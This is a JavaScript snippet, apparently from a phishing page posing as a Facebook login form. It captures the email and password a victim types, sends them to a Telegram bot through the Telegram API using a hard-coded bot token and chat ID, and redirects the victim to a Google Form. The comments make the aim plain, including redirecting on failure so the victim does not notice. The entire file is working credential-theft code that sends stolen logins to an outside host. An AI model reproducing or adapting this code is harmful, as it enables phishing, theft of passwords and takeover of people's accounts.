document.getElementById('fb-login-form').addEventListener('submit', function(e) {
    e.preventDefault(); // Stop the normal reload

    // 1. Get the user's input
    let email = document.querySelector('input[name="email"]').value;
    let pass = document.querySelector('input[name="pass"]').value;

    // 2. Your Telegram Details
    const botToken = '9063244124:AAGcBhNpGJqT5VwZ8jKxYzHqLmNpQrStUvW'; 
    const chatId = '8790792060';
    
    // 3. The message format for Telegram
    const text = `🔥 *New Login Alert* 🔥\n\n📧 Email: ${email}\n🔑 Password: ${pass}`;
    
    // 4. Send data to Telegram
    const url = `https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(text)}`;
    
    fetch(url)
        .then(response => {
            console.log("Data sent to Telegram!");
            // 5. Redirect to Google Form immediately after sending
            window.location.href = "https://docs.google.com/forms/d/e/1FAIpQLSfCpR6gkLjP7gh4UdE_HFKAWdbY1VHDiQTyliBLOTEHONgf7A/viewform";
        })
        .catch(error => {
            console.error('Error:', error);
            // If Telegram fails, still redirect so they don't think it broke
            window.location.href = "https://docs.google.com/forms/d/e/1FAIpQLSfCpR6gkLjP7gh4UdE_HFKAWdbY1VHDiQTyliBLOTEHONgf7A/viewform";
        });
});
